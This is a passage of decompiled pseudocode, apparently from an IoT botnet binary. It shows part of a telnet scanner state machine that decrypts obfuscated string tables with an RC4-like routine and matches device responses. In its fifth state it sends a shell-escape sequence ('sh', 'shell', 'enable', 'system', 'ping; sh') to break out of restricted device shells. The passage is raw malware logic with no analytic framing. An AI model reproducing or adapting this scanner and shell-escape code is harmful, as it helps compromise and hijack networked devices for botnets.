                                  uVar88 = uVar91 << 0xd | uVar72 >> 0x13;
                                  uVar85 = local_19a4 ^ uVar52 ^ uVar85 << 0x11 ^ uVar73;
                                  uVar52 = uVar72 ^ uVar73;
                                  local_19a4 = uVar85 ^ uVar94 << 0x11;
                                  uVar85 = uVar85 ^ uVar94;
                                  uVar76 = uVar76 ^ uVar44;
                                  iVar35 = iVar33 + iVar34 * 8;
                                  iVar34 = iVar34 + 1;
                                  uVar69 = ((undefined4 *)((int)puVar79 + uVar90))[1];
                                  *(undefined4 *)(iVar35 + 0x18) =
                                       *(undefined4 *)((int)puVar79 + uVar90);
                                  *(undefined4 *)(iVar35 + 0x1c) = uVar69;
                                } while (iVar34 != 0x12);
                                *(undefined1 *)(iVar33 + 0x198) = 0x14;
                                DAT_00086868 = uVar52;
                                DAT_0008686c = uVar93;
                                DAT_00086870 = uVar85;
                                DAT_00086874 = uVar76;
                                DAT_00086878 = local_19a4;
                                DAT_0008687c = (int *)local_198c;
                                DAT_00086880 = uVar88;
                                DAT_00086884 = uVar89;
                                goto LAB_000502a8;
                              }
                              if (-1 < (int)*puVar74) {
                                FUN_00062d9c();
                              }
                              if (*piVar59 != 0) {
                                thunk_FUN_0005ae1c();
                                *piVar59 = 0;
                                *piVar58 = 0;
                                *puVar57 = 0;
                              }
                              if (*piVar60 != 0) {
                                thunk_FUN_0005ae1c();
                                *piVar60 = 0;
                                *pbVar62 = 0;
                              }
                              *piVar77 = 0;
                              *puVar74 = 0xffffffff;
                              break;
                            }
                            uVar52 = *(byte *)(iVar27 + (int)puVar42) - 0x23;
                            if (0x1b < uVar52) {
                              puVar48 = (uint *)((int)puVar42 + -1);
                              if (uVar52 < 0x1c) goto LAB_0004c9b8;
                              goto LAB_0004c980;
                            }
                            puVar48 = puVar42;
                            if ((1 << (uVar52 & 0xff) & 0x8800007U) == 0) {
                              puVar48 = puVar82;
                            }
                            puVar82 = puVar48;
                            puVar48 = (uint *)((int)puVar42 + -1);
                            if (0x1b < uVar52) goto LAB_0004c980;
LAB_0004c9b8:
                            puVar48 = (uint *)((int)puVar42 + -1);
                            if ((1 << (uVar52 & 0xff) & 0x8800007U) != 0) goto joined_r0x0005005c;
                          } while( true );
                        case 4:
                          if (*(char *)((int)DAT_000867ec + 0x16e) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x5a];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5b);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                pcVar67 = (char *)((uint)*pbVar92 ^ uVar76 >> 4 ^
                                                  (uVar93 << 3 | uVar76 >> 5));
                                *pbVar92 = (byte)pcVar67;
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x16e) = 0;
                          }
                          uVar97 = FUN_00051c38(puVar79[0x5a],&DAT_00014dfa);
                          puVar79 = DAT_000867ec;
                          puVar82 = (uint *)((ulonglong)uVar97 >> 0x20);
                          piVar45 = (int *)uVar97;
                          if (*(char *)((int)DAT_000867ec + 0x16e) == '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x5a];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5b);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            puVar82 = extraout_r1_02;
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              puVar82 = (uint *)0x0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                puVar82 = (uint *)((uint)bVar51 + (int)puVar82);
                                sVar1 = (short)iVar33 + ((ushort)puVar82 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + ((uint)puVar82 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + ((uint)puVar82 & 0xff)) = bVar51;
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + (int)puVar82 & 0xffU)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                pcVar67 = (char *)((uint)*pbVar92 ^ uVar76 >> 4 ^
                                                  (uVar93 << 3 | uVar76 >> 5));
                                *pbVar92 = (byte)pcVar67;
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x16e) = 1;
                          }
                          puVar78 = (uint *)*puVar66;
                          puVar48 = puVar78;
LAB_0004c3e4:
                          do {
                            puVar42 = puVar48;
                            if ((int)puVar42 < 2) {
                              if (piVar45 != (int *)0x0) {
                                iVar33 = piVar45[1];
                                if (iVar33 < 1) {
                                  puVar82 = (uint *)0x0;
                                }
                                else {
                                  iVar35 = *piVar45;
                                  iVar34 = 0;
                                  do {
                                    iVar36 = *(int *)(iVar35 + iVar34 * 4);
                                    puVar82 = (uint *)FUN_000617fc(iVar36);
                                    if (puVar82 <= puVar78) {
                                      uVar52 = 0;
                                      iVar37 = iVar31;
                                      do {
                                        puVar48 = (uint *)0x0;
                                        if (puVar82 != (uint *)0x0) {
                                          while( true ) {
                                            pcVar50 = (char *)(uint)*(byte *)(iVar36 + (int)puVar48)
                                            ;
                                            if (pcVar50 != (char *)0x3f) {
                                              pcVar67 = (char *)(uint)*(byte *)(iVar37 + (int)
                                                  puVar48);
                                            }
                                            if (pcVar50 != (char *)0x3f && pcVar67 != pcVar50)
                                            break;
                                            puVar48 = (uint *)((int)puVar48 + 1);
                                            if (puVar82 == puVar48) goto LAB_0004f8c4;
                                          }
                                        }
                                        if (puVar48 == puVar82) {
LAB_0004f8c4:
                                          puVar82 = (uint *)(uVar52 + (int)puVar82);
                                          if (puVar82 != (uint *)0xffffffff) goto LAB_0004ff7c;
                                          break;
                                        }
                                        uVar52 = uVar52 + 1;
                                        iVar37 = iVar37 + 1;
                                      } while (uVar52 <= (uint)((int)puVar78 - (int)puVar82));
                                    }
                                    iVar34 = iVar34 + 1;
                                  } while (iVar34 != iVar33);
                                  puVar82 = (uint *)0x0;
LAB_0004ff7c:
                                  if (0 < iVar33) {
                                    iVar34 = 0;
                                    do {
                                      if (*(int *)(*piVar45 + iVar34 * 4) != 0) {
                                        thunk_FUN_0005ae1c();
                                        iVar33 = piVar45[1];
                                        *(undefined4 *)(*piVar45 + iVar34 * 4) = 0;
                                      }
                                      iVar34 = iVar34 + 1;
                                    } while (iVar34 < iVar33);
                                  }
                                }
                                if (*piVar45 != 0) {
                                  thunk_FUN_0005ae1c();
                                }
                                thunk_FUN_0005ae1c(piVar45);
                                puVar48 = puVar82;
                                if (0 < (int)puVar82) goto LAB_0004ceb8;
                                goto LAB_0004bd4c;
                              }
                              goto LAB_00051200;
                            }
                            uVar52 = *(byte *)(iVar27 + (int)puVar42) - 0x23;
                            if (0x1b < uVar52) {
                              puVar48 = (uint *)((int)puVar42 + -1);
                              if (uVar52 < 0x1c) goto LAB_0004c41c;
                              goto LAB_0004c3e4;
                            }
                            puVar48 = puVar42;
                            if ((1 << (uVar52 & 0xff) & 0x8800007U) == 0) {
                              puVar48 = puVar82;
                            }
                            puVar82 = puVar48;
                            puVar48 = (uint *)((int)puVar42 + -1);
                            if (0x1b < uVar52) goto LAB_0004c3e4;
LAB_0004c41c:
                            puVar48 = (uint *)((int)puVar42 + -1);
                          } while ((1 << (uVar52 & 0xff) & 0x8800007U) == 0);
                          puVar48 = puVar82;
                          if ((int)puVar82 < 1) goto LAB_0004bd4c;
LAB_0004ceb8:
                          uVar52 = *puVar74;
                          uVar84 = *(undefined4 *)(*piVar56 + 4);
                          uVar69 = FUN_000617fc(uVar84);
                          FUN_0005d2e8(uVar52,uVar84,uVar69);
                          FUN_0005d2e8(*puVar74,"\r\n",2);
                          *piVar77 = 5;
                          break;
                        case 5:
                          if (*(char *)((int)DAT_000867ec + 0x176) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x5c];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5d);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x176) = 0;
                          }
                          pcVar67 = local_1980;
                          local_198c = (uint *)FUN_00051c38(puVar79[0x5c],&DAT_00014dfa);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x176) == '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x5c];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5d);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                pcVar67 = (char *)((uint)*pbVar92 ^ uVar76 >> 4 ^
                                                  (uVar93 << 3 | uVar76 >> 5));
                                *pbVar92 = (byte)pcVar67;
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x176) = 1;
                            iVar33 = ((int *)local_198c)[1];
                          }
                          else {
                            iVar33 = ((int *)local_198c)[1];
                          }
                          if (0 < iVar33) {
                            uVar52 = *puVar66;
                            iVar34 = 0;
                            iVar35 = *local_198c;
                            do {
                              iVar36 = *(int *)(iVar35 + iVar34 * 4);
                              uVar76 = FUN_000617fc(iVar36);
                              if (uVar76 <= uVar52) {
                                uVar85 = 0;
                                iVar37 = iVar31;
                                do {
                                  uVar93 = 0;
                                  if (uVar76 != 0) {
                                    while( true ) {
                                      pcVar50 = (char *)(uint)*(byte *)(iVar36 + uVar93);
                                      if (pcVar50 != (char *)0x3f) {
                                        pcVar67 = (char *)(uint)*(byte *)(iVar37 + uVar93);
                                      }
                                      if (pcVar50 != (char *)0x3f && pcVar67 != pcVar50) break;
                                      uVar93 = uVar93 + 1;
                                      if (uVar76 == uVar93) goto LAB_0004e5e4;
                                    }
                                  }
                                  if (uVar93 == uVar76) {
LAB_0004e5e4:
                                    if (uVar85 + uVar76 != -1) goto LAB_00050ffc;
                                    break;
                                  }
                                  uVar85 = uVar85 + 1;
                                  iVar37 = iVar37 + 1;
                                } while (uVar85 <= uVar52 - uVar76);
                              }
                              iVar34 = iVar34 + 1;
                            } while (iVar34 != iVar33);
                            if (0 < iVar33) {
                              iVar34 = 0;
                              do {
                                if (*(int *)(*local_198c + iVar34 * 4) != 0) {
                                  thunk_FUN_0005ae1c();
                                  iVar33 = ((int *)local_198c)[1];
                                  *(undefined4 *)(*local_198c + iVar34 * 4) = 0;
                                }
                                iVar34 = iVar34 + 1;
                              } while (iVar34 < iVar33);
                            }
                          }
                          if (*local_198c != 0) {
                            thunk_FUN_0005ae1c();
                          }
                          thunk_FUN_0005ae1c(local_198c);
                          puVar48 = (uint *)*puVar66;
                          puVar82 = puVar66;
                          do {
                            puVar78 = puVar48;
                            if ((int)puVar78 < 2) goto LAB_00051200;
                            uVar52 = *(byte *)(iVar27 + (int)puVar78) - 0x23;
                            puVar48 = puVar82;
                            if ((uVar52 < 0x1c) &&
                               (puVar48 = puVar78, (1 << (uVar52 & 0xff) & 0x8800007U) == 0)) {
                              puVar48 = puVar82;
                            }
                            puVar82 = puVar48;
                            puVar48 = (uint *)((int)puVar78 + -1);
                          } while ((0x1b < uVar52) ||
                                  (puVar48 = (uint *)((int)puVar78 + -1),
                                  (1 << (uVar52 & 0xff) & 0x8800007U) == 0));
                          FUN_0005d2e8(*puVar74,
                                       "sh\r\nshell\r\nenable\r\nsystem\r\nping; sh\r\n\r\n",0x27);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x17e) != '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x5e];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                if (-1 < (int)uVar76) {
                                  uVar93 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar76 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar93;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x17e) = 0;
                          }
                          uVar84 = puVar79[0x5e];
                          uVar52 = *puVar74;
                          uVar69 = FUN_000617fc(uVar84);
                          FUN_0005d2e8(uVar52,uVar84,uVar69);
                          FUN_0005d2e8(*puVar74,"\r\n",2);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x17e) == '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x5e];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x17e) = 1;
                          }
                          *piVar77 = 6;
                          break;
                        case 6:
                          if (*(char *)((int)DAT_000867ec + 0x176) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x5c];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5d);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x176) = 0;
                          }
                          local_198c = (uint *)FUN_00051c38(puVar79[0x5c],&DAT_00014dfa);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x176) == '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x5c];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x5d);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar76) {
                                  uVar93 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar76 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar93;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x176) = 1;
                            iVar33 = ((int *)local_198c)[1];
                          }
                          else {
                            iVar33 = ((int *)local_198c)[1];
                          }
                          if (0 < iVar33) {
                            pcVar67 = local_1980;
                            uVar52 = *puVar66;
                            iVar34 = 0;
                            iVar35 = *local_198c;
                            do {
                              iVar36 = *(int *)(iVar35 + iVar34 * 4);
                              uVar76 = FUN_000617fc(iVar36);
                              if (uVar76 <= uVar52) {
                                uVar85 = 0;
                                iVar37 = iVar31;
                                do {
                                  uVar93 = 0;
                                  if (uVar76 != 0) {
                                    while( true ) {
                                      pcVar50 = (char *)(uint)*(byte *)(iVar36 + uVar93);
                                      if (pcVar50 != (char *)0x3f) {
                                        pcVar67 = (char *)(uint)*(byte *)(iVar37 + uVar93);
                                      }
                                      if (pcVar50 != (char *)0x3f && pcVar67 != pcVar50) break;
                                      uVar93 = uVar93 + 1;
                                      if (uVar76 == uVar93) goto LAB_0004db00;
                                    }
                                  }
                                  if (uVar93 == uVar76) {
LAB_0004db00:
                                    if (uVar85 + uVar76 != -1) goto LAB_00050ffc;
                                    break;
                                  }
                                  uVar85 = uVar85 + 1;
                                  iVar37 = iVar37 + 1;
                                } while (uVar85 <= uVar52 - uVar76);
                              }
                              iVar34 = iVar34 + 1;
                            } while (iVar34 != iVar33);
                            if (0 < iVar33) {
                              iVar34 = 0;
                              do {
                                if (*(int *)(*local_198c + iVar34 * 4) != 0) {
                                  thunk_FUN_0005ae1c();
                                  iVar33 = ((int *)local_198c)[1];
                                  *(undefined4 *)(*local_198c + iVar34 * 4) = 0;
                                }
                                iVar34 = iVar34 + 1;
                              } while (iVar34 < iVar33);
                            }
                          }
                          if (*local_198c != 0) {
                            thunk_FUN_0005ae1c();
                          }
                          thunk_FUN_0005ae1c(local_198c);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x186) != '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x60];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                if (-1 < (int)uVar76) {
                                  uVar93 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar76 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar93;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x186) = 0;
                          }
                          pbVar92 = (byte *)puVar79[0x60];
                          uVar76 = *puVar66;
                          uVar52 = FUN_000617fc(pbVar92);
                          if (uVar52 <= uVar76) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            puVar82 = puVar66;
                            do {
                              uVar93 = 0;
                              if (uVar52 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar52 == uVar93) goto LAB_0004dd94;
                                }
                              }
                              if (uVar93 == uVar52) {
LAB_0004dd94:
                                puVar82 = (uint *)(uVar85 + uVar52);
                                goto LAB_0004dd98;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar76 - uVar52);
                          }
                          puVar82 = (uint *)0xffffffff;
LAB_0004dd98:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
